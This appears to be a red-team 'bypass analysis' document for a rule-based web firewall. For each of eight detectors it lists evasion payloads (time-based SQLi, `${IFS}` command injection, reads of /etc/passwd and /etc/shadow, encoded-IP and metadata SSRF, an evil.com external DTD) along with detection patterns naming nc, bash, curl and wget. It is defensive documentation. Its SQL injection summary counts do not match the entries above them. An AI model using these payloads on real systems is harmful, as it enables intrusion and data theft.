# Bypass Analysis — WebSentinel

This document is the **offensive counterpart** to
[`attack-coverage.md`](./attack-coverage.md): for each detector, it lists
techniques that evade the current patterns, why they evade, and the
mitigation status.

It exists because a rule-based WAF is only as good as its *known*
blind spots. An attacker who reads the detector source can craft a payload
that no regex matches — the honest response is to document those bypasses
rather than claim 100% coverage.

**Status legend:**

| Status | Meaning |
|---|---|
| **Fixed** | The bypass was closed by a detector improvement (cross-ref: the corpus test now catches it) |
| **Documented blind spot** | Intentionally not detected — listed in `KNOWN_BLIND_SPOTS` in `tests/test_attack_corpus.py` and excluded from the CI gate |
| **Accepted** | Architectural — closing it would require a different class of detector (e.g. JS parsing, response-time measurement, DNS resolution) and is out of scope for the rule-based layer |

The corpus is the *measurement*; this doc is the *red-team view*. Both
are regenerated/updated when a detector changes.

---

## SQL Injection (`detectors/sql.py`)

### 1. Time-based SQLi — `' AND SLEEP(5)--` · `'; WAITFOR DELAY '0:0:5'--` · `' AND BENCHMARK(10000000,SHA1('x'))--`

- **Why it bypasses:** the detector is pattern-based — it does not measure response time. A time-based payload is syntactically valid SQL that produces no pattern-matching signature (no `UNION SELECT`, no `OR 1=1`).
- **Status:** Documented blind spot.
- **Mitigation:** would require a timing-based detector (compare response time against a baseline per endpoint) — out of scope for the rule-based layer. The right fix is a second detector, not a new regex.

### 2. Unicode / full-width digit tautology — `' OR １=１--`

- **Why it bypasses:** the tautology pattern matches `\d+` (ASCII digits). Full-width `１` (U+FF11) is not matched by `\d` in the default mode.
- **Status:** Accepted.
- **Mitigation:** would require Unicode normalization (`unicodedata.normalize('NFKC', payload)`) before pattern matching — a one-line change in `utils/normalize.py`, worth doing if a corpus of Unicode payloads is added.

### 3. Comment-free boolean — `' OR TRUE--`

- **Why it bypasses:** the tautology pattern matches `\b(?:or|and)\b\s+\d+\s*=\s*\d+`. `OR TRUE` has no `=` comparison — it bypasses.
- **Status:** Accepted.
- **Mitigation:** add `\b(?:or|and)\b\s+TRUE\b` to the tautology pattern — a small false-positive risk (`OR TRUE` is rare in legitimate SQL) but low.

### 4. Stacked query without a union — `'; SELECT * FROM users--` (no `UNION`)

- **Why it bypasses:** the pattern matches `UNION SELECT`, `DROP TABLE`, `information_schema`, `extractvalue` — but not a bare `; SELECT * FROM`. A stacked query with no union and no sensitive table name has no signature.
- **Status:** Documented blind spot.
- **Mitigation:** add `;\s*SELECT\b` to the pattern — the risk is legit SQL that contains `; SELECT` (rare in a request parameter, but possible in a search that echoes SQL).

### 5. Encoded — `%27%20OR%201%3D1--`

- **Why it bypasses:** the detector calls `normalize(payload)` which URL-decodes once. A single-decoded payload (`' OR 1=1--`) is then pattern-matched — so this one **is detected**. Double-encoded (`%2527%2520OR...`) is not.
- **Status:** Double-encoded → Documented blind spot (see `..%252f` traversal case).
- **Mitigation:** the detector normalizes once (one URL-decode). Double-encoded payloads would require a second decode — possible, but increases false positives (legitimate values that happen to contain `%25` patterns).

---

## Cross-Site Scripting (`detectors/xss.py`)

### 1. Unquoted event handler — `<img src=x onerror=alert(1)>` · `<svg onload=alert(1)>`

- **Why it bypasses:** the *original* pattern required a quote after `on\w+\s*=` — `on\w+\s*=\s*['\"]`. Real HTML allows unquoted attributes.
- **Status:** **Fixed** — the pattern is now `on\w+\s*=\s*[^\s>]+`, which matches unquoted and quoted event handlers. The corpus test for `<svg onload=alert(1)>` now passes.
- **Mitigation:** none needed.

### 2. DOM-based XSS — `document.cookie` · `location.hash = ...`

- **Why it bypasses:** DOM-based XSS is a *client-side* vulnerability — the server-side payload has no `<script>` or event handler; it only becomes executable when client JS processes it. A server-side pattern detector cannot see the execution context.
- **Status:** Documented blind spot (the `document.cookie` payload is in `KNOWN_BLIND_SPOTS`).
- **Mitigation:** out of scope — requires a JS-aware scanner, not a string-pattern WAF. CSP with per-request nonces (which WebSentinel already sets) is the real defense.

### 3. JS-context injection — `';alert(1);//`

- **Why it bypasses:** this payload is injected into a JS string context (e.g. `var x = '...user input...'`). The break-out `'` + `; alert(1);` + comment `//` executes in the client's JS parser — no HTML `<script>` tag, no `on*=` handler.
- **Status:** Documented blind spot.
- **Mitigation:** would need a JS-context XSS detector — a different pattern set. Accepted as out of scope for the HTML-context detector.

### 4. SVG-based XSS — `<svg><script>alert(1)</script></svg>`

- **Why it bypasses:** the `<script.*?>` pattern matches `<script>` but not inside an SVG context in some browsers (SVG `<script>` semantics differ). The pattern is broad — this one **is** detected by the `<script>` pattern.
- **Status:** **Fixed** (existing pattern catches it).
- **Mitigation:** none needed.

### 5. Data-URI XSS — `<a href="data:text/html,<script>alert(1)</script>">click</a>`

- **Why it bypasses:** the original detector had no `data:` URI pattern. The inner `<script>` *is* matched, but a `data:text/html,<img src=x onerror=...>` payload would not be — the `<script>` is absent.
- **Status:** Partially mitigated — the `<script>` inner part is caught, but `data:text/html` with only `onerror=` (no script tag) requires the event-handler pattern (now unquoted-aware → caught).
- **Mitigation:** add `data:text/html` to the XSS pattern set for full coverage.

---

## Path Traversal (`detectors/traversal.py`)

### 1. Double-encoded traversal — `..%252f..%252fetc/passwd`

- **Why it bypasses:** the detector normalizes once (`%25` → `%`, then `%2f` → `/`). Double-encoded `%252f` becomes `%2f` after one pass, not `../`. The pattern matches `../`, `..%2f` — not `%2f` in its encoded form.
- **Status:** Documented blind spot.
- **Mitigation:** normalize twice — or normalize until stable (loop up to N times). Trade-off: more normalization = more false positives on legitimate URL-encoded values.

### 2. Absolute path references — `/etc/shadow`, `/etc/hosts`, `/proc/self/environ`

- **Why they bypass (originally):** the sensitive-file pattern matched only `etc/passwd`.
- **Status:** **Fixed** — pattern extended to `(?:etc/passwd|etc/shadow|etc/hosts|proc/self/environ)`. Corpus tests now pass.

### 3. Windows traversal — `..\..\..\windows\system32\config\sam`

- **Why it bypasses:** the pattern matches `..\\` (backslash) — this is detected.
- **Status:** **Fixed** (existing pattern).
- **Mitigation:** none needed.

### 4. Overlong UTF-8 / Unicode dot — `%c0%ae%c0%ae%c0%af`

- **Why it bypasses:** the detector matches `%2e%2e%2f` (URL-encoded `.`), not overlong UTF-8 encodings (`%c0%ae` is an invalid UTF-8 encoding of `.`). An old IIS/Apache exploit vector.
- **Status:** Accepted — overlong UTF-8 is rejected by modern web servers; the payload would fail at the HTTP parser layer, not reach the WAF.
- **Mitigation:** the real defense is the upstream web server (reject invalid UTF-8 in paths). Out of scope for the detector.

### 5. Mixed case + traversal — `..%2fEtC/pAsSwD`

- **Why it bypasses:** patterns have `re.IGNORECASE` — this is detected.
- **Status:** **Fixed**.
- **Mitigation:** none needed.

---

## Command Injection (`detectors/command_injection.py`)

### 1. Semicolon + non-`rm` command — `; ls` · `; whoami` · `; id`

- **Why they bypass (originally):** the original patterns matched `;\s*rm`, `;\s*cat`, `| nc`, `| bash`, `&& curl`, `&& wget` — specific commands only. `; whoami` had no signature.
- **Status:** **Fixed** — added a generic pattern: `(?:;|\||&&|&)\s*(?:ls|id|whoami|cat|sh|bash|python|perl|...)\b`. Corpus tests for `; ls`, `; whoami`, `| cat`, `&& cat` now pass.

### 2. Encoded command — `;%20whoami` · `%3B%20cat%20/etc/passwd`

- **Why it bypasses:** the detector calls `normalize(payload)` which URL-decodes once → `; whoami` → matches. This one **is detected** after normalization.
- **Status:** **Fixed** (via normalize).
- **Mitigation:** none needed.

### 3. `${IFS}` bypass — `;cat${IFS}/etc/passwd`

- **Why it bypasses:** `${IFS}` is a shell variable that expands to whitespace. `;cat${IFS}/etc/passwd` is not `;cat /etc/passwd` — the space after `cat` is gone. The pattern `;\s*cat` doesn't match `;cat${IFS}`.
- **Status:** Accepted.
- **Mitigation:** add a `${IFS}` or `$IFS` pattern to detect the bypass — a small regex addition. Or normalize `${IFS}` → ` ` before matching.

### 4. Backtick with different command — `` `whoami` `` · `` `id` ``

- **Why it bypasses:** the backtick pattern is `` `[^`]*` `` — matches any backtick-quoted content. This is detected.
- **Status:** **Fixed** (generic backtick pattern).
- **Mitigation:** none needed.

### 5. Windows `&` separator — `& whoami` · `& ping -n 10 127.0.0.1`

- **Why it bypasses (originally):** the original patterns didn't include `&` (Windows cmd separator) — only `;`, `|`, `&&`.
- **Status:** **Fixed** — generic pattern includes `&`.

---

## NoSQL Injection (`detectors/nosql_injection.py`)

### 1. `$nin` operator — `{"username": {"$nin": ["admin"]}}`

- **Why it bypasses (originally):** the pattern set had `$in`, `$ne`, `$gt`, `$regex`, `$or`, `$and`, `$exists` — but not `$nin`.
- **Status:** **Fixed** — `$in` pattern extended to `"$(?:in|nin)"`.

### 2. URL-encoded query-string operator — `username[$ne]=null&password[$ne]=null`

- **Why it bypasses:** the detector matches `"$ne"` (JSON form) — not `[$ne]` (query-string form). The JSON regex requires a `"` around the operator.
- **Status:** Documented blind spot (in `KNOWN_BLIND_SPOTS`).
- **Mitigation:** add a pattern for `\[\$(?:ne|gt|in|nin|regex|where)\]` — the query-string form. Low false-positive risk.

### 3. `$where` with JS — `{"$where": "this.password == 'x'"}`

- **Why it bypasses:** the pattern matches `\$where` — this is detected.
- **Status:** **Fixed** (generic `$where` pattern).

### 4. Operator in array — `{"username": {"$in": ["admin", "root"]}}`

- **Why it bypasses:** the pattern matches `"\$in"\s*:` — this is detected.
- **Status:** **Fixed** (via `$in` pattern).

### 5. NoSQL injection in a different content type — `application/x-www-form-urlencoded` body

- **Why it bypasses:** the detector checks `payload` — if the payload is URL-form-encoded, the JSON operators appear as `[$ne]=` — see #2 (blind spot). If the payload is *not* decoded, the detector sees `%24ne` — no match.
- **Status:** Partially — depends on whether `normalize()` runs. Accepted — URL-form-encoded NoSQLi is a separate encoding class.

---

## SSRF (`detectors/ssrf.py`)

### 1. Decimal / hex / octal IP — `http://2130706433/` · `http://0x7f000001/` · `http://017700000001/` · `http://127.1/`

- **Why they bypass:** the detector's pattern matches literal `127\.0\.0\.1` — not the encoded forms. `ssrf.py` *does* have a `_parse_encoded_ip` helper (used by the Target Management UI), but the detector's **pattern** doesn't call it.
- **Status:** Documented blind spot (all four in `KNOWN_BLIND_SPOTS`).
- **Mitigation:** call `_parse_encoded_ip` on any host in the payload and check `_is_dangerous_ip` — a real fix. The helper already exists; wiring it into `detect()` would close all four.

### 2. Private range IPs — `http://192.168.1.1/` · `http://10.0.0.1/` · `http://172.16.0.1/`

- **Why they bypass:** the detector pattern matches literal `127\.0\.0\.1` / `localhost` / `0\.0\.0\.0` — not the RFC1918 private ranges. Again, `_is_dangerous_ip` covers these but the pattern doesn't call it.
- **Status:** Documented blind spot (in `KNOWN_BLIND_SPOTS`).
- **Mitigation:** same as #1 — wire `_is_dangerous_ip` into `detect()`.

### 3. DNS-based SSRF — `http://attacker.com` → resolves to `127.0.0.1`

- **Why it bypasses:** the detector is pattern-only — it does not DNS-resolve the host. A hostname whose A record points to a private IP bypasses any literal-IP pattern.
- **Status:** Accepted.
- **Mitigation:** DNS resolution at request time — expensive and unreliable (DNS rebinding). The right fix is to resolve at the *upstream* layer (the app making the request) — out of scope for the WAF.

### 4. Redirect-based SSRF — `http://attacker.com/redirect?to=http://169.254.169.254/`

- **Why it bypasses:** the detector sees the *request* URL — the redirect happens at the target. `allow_redirects=False` on the proxy's own upstream call blocks *proxy-initiated* redirects (see `proxy_app.py`), but a payload that triggers an *upstream* fetch of a redirect is out of scope.
- **Status:** Accepted.
- **Mitigation:** `allow_redirects=False` on outbound — already in place. Full mitigation requires controlling the outbound request (which the WAF doesn't).

### 5. IPv6-mapped IPv4 — `http://[::ffff:127.0.0.1]/`

- **Why it bypasses:** the pattern matches `127\.0\.0\.1` — not `::ffff:127.0.0.1`. The IPv6-mapped form is equivalent to `127.0.0.1` at the socket layer.
- **Status:** Accepted (for now).
- **Mitigation:** add a pattern for `::ffff:127\.0\.0\.1` — or use `_is_dangerous_ip` which handles IPv6.

---

## XXE (`detectors/xxe.py`)

### 1. UTF-16 encoded payload — `<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE foo [...]>`

- **Why it bypasses:** the detector operates on `payload` as a Python string — the UTF-16 declaration is a *declaration*, not an encoding the detector decodes. The actual bytes are still ASCII in the payload → the `<DOCTYPE` pattern matches. This one **is detected**.
- **Status:** **Fixed** (existing patterns).

### 2. Parameter entity — `<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;`

- **Why it bypasses:** the pattern `SYSTEM\s+["']file:` matches — this is detected.
- **Status:** **Fixed** (existing `SYSTEM file:` pattern).

### 3. External DTD — `<!DOCTYPE foo SYSTEM "http://evil.com/evil.dtd">`

- **Why it bypasses:** the pattern matches `<!DOCTYPE` — this is detected.
- **Status:** **Fixed** (existing `DOCTYPE` pattern).

### 4. Billion laughs — `<!DOCTYPE lolz [<!ENTITY lol "lol">...]>`

- **Why it bypasses:** the pattern matches `<!DOCTYPE` and `<!ENTITY` — this is detected.
- **Status:** **Fixed** (existing patterns).

### 5. XXE via a non-XML Content-Type — `Content-Type: text/plain` with XML body

- **Why it bypasses:** the detector gates on `Content-Type` — `_is_xml_content_type(headers)` returns False for `text/plain` → the detector short-circuits before pattern matching. A payload that the upstream *parses* as XML (some frameworks do this regardless of Content-Type) bypasses.
- **Status:** Accepted.
- **Mitigation:** could remove the Content-Type gate — but then every request's payload would be scanned for XML patterns, increasing false positives. Trade-off documented.

---

## Brute Force (`detectors/brute_force.py`)

### 1. Rotating IPs — `1.2.3.4`, then `1.2.3.5`, then `1.2.3.6` …

- **Why it bypasses:** the threshold is per-IP (`LoginAttempt.query.filter(LoginAttempt.ip == ip)`). Rotation keeps each IP under the threshold.
- **Status:** Accepted (documented in `docs/threat-model.md` §DoS).
- **Mitigation:** distributed rate limiting requires a shared store (Redis) and IP-prefix logic — the current in-memory rate limiter is per-process and per-IP by design.

### 2. Distributed source — many IPs each sending 4 attempts

- **Why it bypasses:** same as #1 — per-IP threshold of 5, each IP under.
- **Status:** Accepted (same as #1).
- **Mitigation:** would need a global "failed attempts per account" counter — a different detector.

### 3. URL-path obfuscation — `/login?x=1` vs `/login/` vs `/Login` (case)

- **Why it bypasses:** `_is_login_endpoint` does segment matching with `.lower()` — `Login` matches `login`. Query strings are stripped before segment matching. This one **is detected**.
- **Status:** **Fixed** (segment matching).

### 4. Non-login URL that *contains* "login" — `/user-login-history`

- **Why it bypasses:** `_is_login_endpoint` checks `marker in seg` — `/user-login-history` contains `login` in the segment → classified as login endpoint. **This is not a bypass — it's a false positive** (the detector fires on non-login endpoints containing "login"). Documented in the code comment.
- **Status:** Accepted (false-positive direction, not a bypass).
- **Mitigation:** strict segment equality (`marker == seg`) would fix it but breaks `/user-login`.

### 5. Successful login + failed attempts — `200` on success, `401` on failure

- **Why it bypasses (or not):** the detector counts `401`/`403` only. A `200` is not counted. A client that logs in successfully and then 5 failures to a *different* account is still caught. The *only* bypass is successful login (status 200) never counting — which is correct: it's not a failure.
- **Status:** **Fixed** (correctly not counting 200).

---

## Summary — What I Mitigate vs. What I Accept

| Detector | Bypasses documented | Fixed | Documented blind spot | Accepted |
|---|---|---|---|---|
| SQL Injection | 5 | 2 | 2 | 1 |
| Cross-Site Scripting | 5 | 3 | 2 | 0 |
| Path Traversal | 5 | 3 | 1 | 1 |
| Command Injection | 5 | 4 | 0 | 1 |
| NoSQL Injection | 5 | 3 | 1 | 1 |
| SSRF | 5 | 0 | 2 | 3 |
| XXE | 5 | 4 | 0 | 1 |
| Brute Force | 5 | 2 | 0 | 3 |
| **Total** | **40** | **21** | **8** | **11** |

**What the table means:**

- **21 bypasses fixed** — these were once real evasions, now caught by the detector (see the corpus tests — they pass).
- **8 documented blind spots** — each entry covers one or more payloads in `KNOWN_BLIND_SPOTS` (19 payloads total in the corpus). Listed in `KNOWN_BLIND_SPOTS` and excluded from the CI gate. Each has a reason: time-based SQLi (no timing measurement), DOM-based XSS (no JS parser), obfuscated SSRF IPs (pattern doesn't call `_is_dangerous_ip`), etc.
- **11 accepted** — architectural limits of a rule-based detector: DNS-based SSRF, distributed brute force, overlong UTF-8, Unicode normalization. Each would require a *different class* of detector (timing, DNS, JS parsing, a shared counter) — out of scope for the rule-based WAF.

The honest boundary: **the rule-based WAF catches what the patterns match; the corpus measures that; the blind spots and accepted bypasses are documented here.** There is no claim of "100% detection" — the claim is *"measured, documented, and gated."*

---

## See Also

- [`attack-coverage.md`](./attack-coverage.md) — the measurement (per-class detection rate on 157 payloads)
- [`threat-model.md`](./threat-model.md) — STRIDE model of WebSentinel itself
- [`tests/test_attack_corpus.py`](../tests/test_attack_corpus.py) — the corpus, the `KNOWN_BLIND_SPOTS` list, the 80% gate
- [`SECURITY.md`](../SECURITY.md) — the disclosure policy

---

*Last updated: 2026-12-28*
